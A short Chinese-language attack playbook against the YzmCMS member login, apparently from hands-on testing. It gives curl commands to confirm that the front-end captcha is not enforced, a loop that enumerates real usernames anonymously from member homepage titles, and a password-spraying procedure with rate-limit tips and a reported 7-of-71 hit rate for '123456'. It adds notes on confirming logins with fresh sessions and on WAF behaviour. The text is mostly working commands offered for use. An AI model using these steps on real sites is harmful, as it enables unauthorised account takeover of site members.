# 适用条件
- YzmCMS 会员站（V7.5 实测），前台会员登录 /member/index/login.html，验证码图 /api/index/code.html
- 判据：不带 code / code=随机 的 POST 返回「用户名或密码错误！」而非「验证码不正确」

# 1) 判验证码
curl -c c.txt -b c.txt http://TARGET/member/index/login.html
curl -b c.txt -X POST -H 'X-Requested-With: XMLHttpRequest' \
  --data 'username=admin&password=x&dosubmit=登录' http://TARGET/member/index/login.html
# -> {"status":0,"message":"用户名或密码错误！"}  = 不校验验证码

# 2) 枚举用户名（匿名）
for i in $(seq 1 500); do curl -s http://TARGET/member/myhome/init/userid/$i.html | grep -o '<title>[^<]*'; done
# <title>xxx 的会员主页</title> 即真实用户名；uid=1,3,38…（38 常见为 admin）

# 3) 喷洒（每分钟限速、每账号少试几次）
POST /member/index/login.html  username=<u>&password=<p>&dosubmit=登录
# 成功：{"status":1,"message":"登录成功！"} + Set-Cookie: yzmphp__userid/__username/__groupid/__nickname
# 实测 123456 命中率 7/71

# 坑
- 已登录会话再 POST 登录接口恒返回「登录成功」但身份不换 → 判真必须用全新会话
- 邮箱也能当登录名：username=绑定邮箱 同样可登
- 写面（头像上传/改密/备忘）常被前置 WAF 打 IIS 403.0；提交前注意后端若有服务端校验（如手机号正则）需满足
- 后台 /admin/index/login.html 是真校验图形码，别把前台结论套过去